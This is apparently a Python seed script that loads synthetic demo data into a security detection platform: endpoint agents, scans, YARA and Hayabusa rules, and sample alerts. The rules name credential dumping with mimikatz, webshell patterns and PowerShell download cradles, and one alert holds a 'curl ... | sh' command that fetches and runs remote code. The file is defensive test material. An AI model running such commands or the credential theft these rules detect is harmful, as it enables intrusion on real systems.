"""Deterministic demo fixtures for the Phoenix CA local environment."""

import asyncio
import io
import uuid
import zipfile
from datetime import datetime, timedelta, timezone

from app.models.agent import Agent, AgentHayabusa, AgentRule
from app.models.detection import Detection
from app.models.hayabusa import HayabusaPackage
from app.models.scan import Scan
from app.models.yara_rule import YaraRule
from app.services.storage import storage_service


DEMO_NAMESPACE = uuid.UUID("ef4fc8c6-1c18-4cb8-b1ac-8efbc5bc1b3f")

YARA_ARTIFACTS = {
    "credential-access": b"""rule Demo_Credential_Access
{
    meta:
        description = "Safe synthetic credential-access indicators"
        author = "Phoenix CA Demo"
    strings:
        $mimikatz = "sekurlsa::logonpasswords" ascii wide nocase
        $lsass = "lsass.dmp" ascii wide nocase
    condition:
        any of them
}
""",
    "webshell": b"""rule Demo_Webshell_Behavior
{
    meta:
        description = "Safe synthetic webshell indicators"
        author = "Phoenix CA Demo"
    strings:
        $php = "eval(base64_decode(" ascii nocase
        $aspx = "ProcessStartInfo" ascii wide
    condition:
        any of them
}
""",
    "powershell": b"""rule Demo_Suspicious_PowerShell
{
    meta:
        description = "Safe synthetic PowerShell indicators"
        author = "Phoenix CA Demo"
    strings:
        $encoded = "-EncodedCommand" ascii wide nocase
        $download = "DownloadString(" ascii wide nocase
    condition:
        any of them
}
""",
}


def demo_id(name: str) -> uuid.UUID:
    """Return a stable ID so reseeding refreshes instead of duplicating data."""
    return uuid.uuid5(DEMO_NAMESPACE, name)


async def _upsert(db, model, seed_key: str, **values):
    record = await db.get(model, demo_id(seed_key))
    created = record is None
    if created:
        record = model(id=demo_id(seed_key), **values)
        db.add(record)
    else:
        for key, value in values.items():
            setattr(record, key, value)
    return record, created


def _hayabusa_package() -> bytes:
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", zipfile.ZIP_DEFLATED) as archive:
        archive.writestr(
            "README.txt",
            "Phoenix CA demo package. All included content is synthetic and safe.\n",
        )
        archive.writestr(
            "rules/demo_suspicious_powershell.yml",
            """title: Demo Suspicious Encoded PowerShell
id: 9fbe71ec-7d2b-4b99-b0cb-4b2639c50cb9
status: test
description: Synthetic rule bundled with Phoenix CA demo data
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\\powershell.exe'
    CommandLine|contains: '-EncodedCommand'
  condition: selection
level: high
""",
        )
    return buffer.getvalue()


async def _upload_artifacts() -> bytes:
    """Keep seeded metadata backed by real, downloadable demo objects."""
    await asyncio.to_thread(storage_service.ensure_buckets)
    for name, content in YARA_ARTIFACTS.items():
        await storage_service.upload_bytes(
            storage_service.bucket_yara,
            f"demo/rules/{name}.yar",
            content,
            "text/plain",
        )

    package = _hayabusa_package()
    await storage_service.upload_bytes(
        storage_service.bucket_hayabusa,
        "demo/hayabusa/windows-event-rules.zip",
        package,
        "application/zip",
    )
    return package


async def seed_demo_data(db, admin_email: str) -> dict[str, int]:
    """Insert or refresh the seed-managed demo dataset in one DB transaction."""
    now = datetime.now(timezone.utc).replace(microsecond=0)
    package = await _upload_artifacts()
    counts = {
        "agents": 0,
        "rules": 0,
        "packages": 0,
        "scans": 0,
        "detections": 0,
        "assignments": 0,
    }

    agent_specs = {
        "fin-ws14": dict(
            hostname="DEMO-FIN-WS14",
            ip="192.0.2.14",
            os="windows",
            arch="x64",
            category="finance",
            cpu_limit=25,
            status="connected",
            last_seen=now - timedelta(minutes=4),
            created_at=now - timedelta(days=92),
            version="1.0.0",
        ),
        "hr-lt22": dict(
            hostname="DEMO-HR-LT22",
            ip="198.51.100.22",
            os="windows",
            arch="x64",
            category="hr",
            cpu_limit=20,
            status="idle",
            last_seen=now - timedelta(minutes=12),
            created_at=now - timedelta(days=68),
            version="1.0.0",
        ),
        "web-prod03": dict(
            hostname="DEMO-WEB-PROD03",
            ip="203.0.113.23",
            os="linux",
            arch="x64",
            category="it",
            cpu_limit=30,
            status="connected",
            last_seen=now - timedelta(minutes=2),
            created_at=now - timedelta(days=144),
            version="1.0.0",
        ),
        "db-prod01": dict(
            hostname="DEMO-DB-PROD01",
            ip="203.0.113.31",
            os="linux",
            arch="x64",
            category="finance",
            cpu_limit=15,
            status="scanning",
            last_seen=now - timedelta(minutes=1),
            created_at=now - timedelta(days=121),
            version="1.0.0",
        ),
        "eng-ws41": dict(
            hostname="DEMO-ENG-WS41",
            ip="192.0.2.41",
            os="windows",
            arch="x64",
            category="engineering",
            cpu_limit=35,
            status="disconnected",
            last_seen=now - timedelta(days=2, hours=3),
            created_at=now - timedelta(days=37),
            version="0.9.8",
        ),
        "dc-core01": dict(
            hostname="DEMO-DC-CORE01",
            ip="198.51.100.10",
            os="windows",
            arch="x64",
            category="it",
            cpu_limit=10,
            status="disconnected",
            last_seen=now - timedelta(hours=6),
            created_at=now - timedelta(days=185),
            version="1.0.0",
        ),
    }
    agents = {}
    for key, values in agent_specs.items():
        agents[key], created = await _upsert(db, Agent, f"agent:{key}", **values)
        counts["agents"] += int(created)

    rule_specs = {
        "credential-access": dict(
            name="DEMO - Credential Access Indicators",
            description="Safe synthetic indicators for credential dumping activity.",
            tags="demo,credential-access,windows",
            uploaded_at=now - timedelta(days=30),
        ),
        "webshell": dict(
            name="DEMO - Webshell Behaviors",
            description="Safe synthetic PHP and ASPX webshell indicators.",
            tags="demo,webshell,server",
            uploaded_at=now - timedelta(days=21),
        ),
        "powershell": dict(
            name="DEMO - Suspicious PowerShell",
            description="Safe synthetic encoded and download-cradle indicators.",
            tags="demo,powershell,windows",
            uploaded_at=now - timedelta(days=14),
        ),
    }
    rules = {}
    for key, values in rule_specs.items():
        rules[key], created = await _upsert(
            db,
            YaraRule,
            f"rule:{key}",
            file_path=f"demo/rules/{key}.yar",
            file_size=len(YARA_ARTIFACTS[key]),
            uploaded_by=admin_email,
            **values,
        )
        counts["rules"] += int(created)

    hayabusa, created = await _upsert(
        db,
        HayabusaPackage,
        "hayabusa:windows-event-rules",
        name="DEMO - Windows Event Rules",
        version="2026.08-demo",
        file_path="demo/hayabusa/windows-event-rules.zip",
        file_size=len(package),
        uploaded_by=admin_email,
        uploaded_at=now - timedelta(days=10),
    )
    counts["packages"] += int(created)

    # key: agent key, days ago, start minutes ago, finish minutes ago, status, summary
    scan_specs = {
        "db-active": ("db-prod01", 0, 18, None, "running", None),
        "fin-recent": ("fin-ws14", 0, 125, 88, "completed", "3 findings"),
        "hr-today": ("hr-lt22", 0, 490, 472, "completed", "2 findings"),
        "web-yesterday": ("web-prod03", 1, 190, 168, "completed", "3 findings"),
        "dc-three-days": (
            "dc-core01",
            3,
            80,
            61,
            "failed",
            "2 findings before agent timeout",
        ),
        "fin-seven-days": ("fin-ws14", 7, 95, 74, "completed", "2 findings"),
        "eng-twelve-days": ("eng-ws41", 12, 155, 131, "completed", "2 findings"),
        "web-twenty-days": ("web-prod03", 20, 210, 181, "completed", "2 findings"),
        "dc-twenty-eight-days": (
            "dc-core01",
            28,
            70,
            52,
            "completed",
            "1 finding",
        ),
    }
    scans = {}
    for key, spec in scan_specs.items():
        agent_key, days, start_minutes, finish_minutes, status, summary = spec
        scans[key], created = await _upsert(
            db,
            Scan,
            f"scan:{key}",
            agent_id=agents[agent_key].id,
            started_at=now - timedelta(days=days, minutes=start_minutes),
            finished_at=(
                None
                if finish_minutes is None
                else now - timedelta(days=days, minutes=finish_minutes)
            ),
            status=status,
            summary=summary,
        )
        counts["scans"] += int(created)

    # key, scan, agent, days ago, minutes ago, stage, severity, message, context
    detection_specs = [
        (
            "active-lsass",
            "db-active",
            "db-prod01",
            0,
            14,
            "yara",
            "critical",
            "[DEMO] Credential-dumping signature matched near a protected process",
            {
                "rule": "Demo_Credential_Access",
                "path": "/var/tmp/lsass.dmp",
                "sha256": "demo-82b4c5",
            },
        ),
        (
            "active-shell",
            "db-active",
            "db-prod01",
            0,
            9,
            "hayabusa",
            "high",
            "[DEMO] Encoded PowerShell launched from an administrative session",
            {
                "event_id": 4688,
                "process": "powershell.exe",
                "command_line": "-EncodedCommand <demo>",
            },
        ),
        (
            "active-service",
            "db-active",
            "db-prod01",
            0,
            4,
            "hayabusa",
            "medium",
            "[DEMO] A new service was registered with an unusual executable path",
            {
                "event_id": 7045,
                "service": "PhoenixDemoSvc",
                "image_path": r"C:\ProgramData\demo-service.exe",
            },
        ),
        (
            "fin-browser",
            "fin-recent",
            "fin-ws14",
            0,
            103,
            "yara",
            "high",
            "[DEMO] Browser credential-store access pattern detected",
            {
                "rule": "Demo_Credential_Access",
                "path": r"C:\Users\analyst\AppData\Local\Browser\Login Data",
            },
        ),
        (
            "fin-dll",
            "fin-recent",
            "fin-ws14",
            0,
            99,
            "yara",
            "medium",
            "[DEMO] Unsigned DLL loaded from a user-writable directory",
            {"path": r"C:\Users\analyst\AppData\Local\Temp\demo.dll", "signer": None},
        ),
        (
            "fin-script",
            "fin-recent",
            "fin-ws14",
            0,
            94,
            "hayabusa",
            "low",
            "[DEMO] Temporary script executed and removed shortly afterward",
            {"event_id": 4688, "path": r"C:\Windows\Temp\inventory-demo.ps1"},
        ),
        (
            "hr-office-child",
            "hr-today",
            "hr-lt22",
            0,
            478,
            "hayabusa",
            "high",
            "[DEMO] Office application spawned a command shell",
            {"event_id": 4688, "parent": "WINWORD.EXE", "process": "cmd.exe"},
        ),
        (
            "hr-run-key",
            "hr-today",
            "hr-lt22",
            0,
            475,
            "hayabusa",
            "medium",
            "[DEMO] User Run key was modified by a document process",
            {
                "event_id": 13,
                "registry_key": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
            },
        ),
        (
            "web-webshell",
            "web-yesterday",
            "web-prod03",
            1,
            180,
            "yara",
            "critical",
            "[DEMO] Webshell-like content found under the application upload directory",
            {
                "rule": "Demo_Webshell_Behavior",
                "path": "/srv/app/uploads/cache-demo.php",
            },
        ),
        (
            "web-pipe-shell",
            "web-yesterday",
            "web-prod03",
            1,
            176,
            "hayabusa",
            "high",
            "[DEMO] Web worker launched a shell with a network download pipeline",
            {
                "parent": "php-fpm",
                "command_line": "curl https://example.invalid/demo | sh",
            },
        ),
        (
            "web-cron",
            "web-yesterday",
            "web-prod03",
            1,
            172,
            "yara",
            "low",
            "[DEMO] Cron configuration changed outside the maintenance window",
            {"path": "/etc/cron.d/phoenix-demo", "user": "www-data"},
        ),
        (
            "dc-replication",
            "dc-three-days",
            "dc-core01",
            3,
            69,
            "hayabusa",
            "critical",
            "[DEMO] Directory replication rights requested by a non-controller account",
            {
                "event_id": 4662,
                "account": "demo-sync",
                "access": "DS-Replication-Get-Changes-All",
            },
        ),
        (
            "dc-ticket",
            "dc-three-days",
            "dc-core01",
            3,
            65,
            "hayabusa",
            "high",
            "[DEMO] Service ticket request used an uncommon encryption type",
            {
                "event_id": 4769,
                "service": "cifs/demo-fileserver",
                "encryption": "RC4",
            },
        ),
        (
            "fin-toolmark",
            "fin-seven-days",
            "fin-ws14",
            7,
            82,
            "yara",
            "medium",
            "[DEMO] Remote administration toolmark found in a temporary directory",
            {
                "rule": "Demo_Suspicious_PowerShell",
                "path": r"C:\Windows\Temp\support-demo.bin",
            },
        ),
        (
            "fin-startup",
            "fin-seven-days",
            "fin-ws14",
            7,
            78,
            "hayabusa",
            "low",
            "[DEMO] Unsigned program added to the user startup folder",
            {
                "path": (
                    r"C:\Users\analyst\AppData\Roaming\Microsoft\Windows"
                    r"\Start Menu\Programs\Startup\demo.exe"
                )
            },
        ),
        (
            "eng-debugger",
            "eng-twelve-days",
            "eng-ws41",
            12,
            142,
            "yara",
            "medium",
            "[DEMO] Debugger memory string matched a credential-access indicator",
            {
                "rule": "Demo_Credential_Access",
                "process": "demo-debugger.exe",
                "disposition": "expected-development-tool",
            },
        ),
        (
            "eng-temp-exe",
            "eng-twelve-days",
            "eng-ws41",
            12,
            137,
            "hayabusa",
            "low",
            "[DEMO] Executable launched from a build-system temporary folder",
            {"event_id": 4688, "process": r"C:\build\tmp\demo-test.exe"},
        ),
        (
            "web-preload",
            "web-twenty-days",
            "web-prod03",
            20,
            197,
            "yara",
            "critical",
            "[DEMO] Dynamic-loader preload entry referenced an unexpected library",
            {
                "path": "/etc/ld.so.preload",
                "library": "/usr/local/lib/libdemo-audit.so",
            },
        ),
        (
            "web-ssh-key",
            "web-twenty-days",
            "web-prod03",
            20,
            188,
            "hayabusa",
            "high",
            "[DEMO] Authorized SSH keys changed for a service account",
            {"path": "/srv/app/.ssh/authorized_keys", "account": "appsvc"},
        ),
        (
            "dc-logons",
            "dc-twenty-eight-days",
            "dc-core01",
            28,
            58,
            "hayabusa",
            "medium",
            "[DEMO] Burst of failed network logons followed by a success",
            {
                "event_ids": [4625, 4624],
                "source_ip": "203.0.113.99",
                "failures": 17,
            },
        ),
    ]
    for spec in detection_specs:
        key, scan_key, agent_key, days, minutes, stage, severity, message, context = (
            spec
        )
        _, created = await _upsert(
            db,
            Detection,
            f"detection:{key}",
            scan_id=scans[scan_key].id,
            agent_id=agents[agent_key].id,
            timestamp=now - timedelta(days=days, minutes=minutes),
            stage=stage,
            severity=severity,
            message=message,
            context=context,
        )
        counts["detections"] += int(created)


    rule_assignments = {
        "fin-ws14": ["credential-access", "powershell"],
        "hr-lt22": ["credential-access", "powershell"],
        "web-prod03": ["webshell"],
        "db-prod01": ["credential-access", "webshell"],
        "eng-ws41": ["powershell"],
        "dc-core01": ["credential-access", "powershell"],
    }
    for agent_key, rule_keys in rule_assignments.items():
        for rule_key in rule_keys:
            assignment = await db.get(
                AgentRule, (agents[agent_key].id, rules[rule_key].id)
            )
            if assignment is None:
                db.add(
                    AgentRule(
                        agent_id=agents[agent_key].id,
                        rule_id=rules[rule_key].id,
                        assigned_at=now - timedelta(days=10),
                    )
                )
                counts["assignments"] += 1

    for agent_key in ("fin-ws14", "hr-lt22", "dc-core01"):
        assignment = await db.get(AgentHayabusa, (agents[agent_key].id, hayabusa.id))
        if assignment is None:
            db.add(
                AgentHayabusa(
                    agent_id=agents[agent_key].id,
                    package_id=hayabusa.id,
                    assigned_at=now - timedelta(days=9),
                )
            )
            counts["assignments"] += 1

    return counts
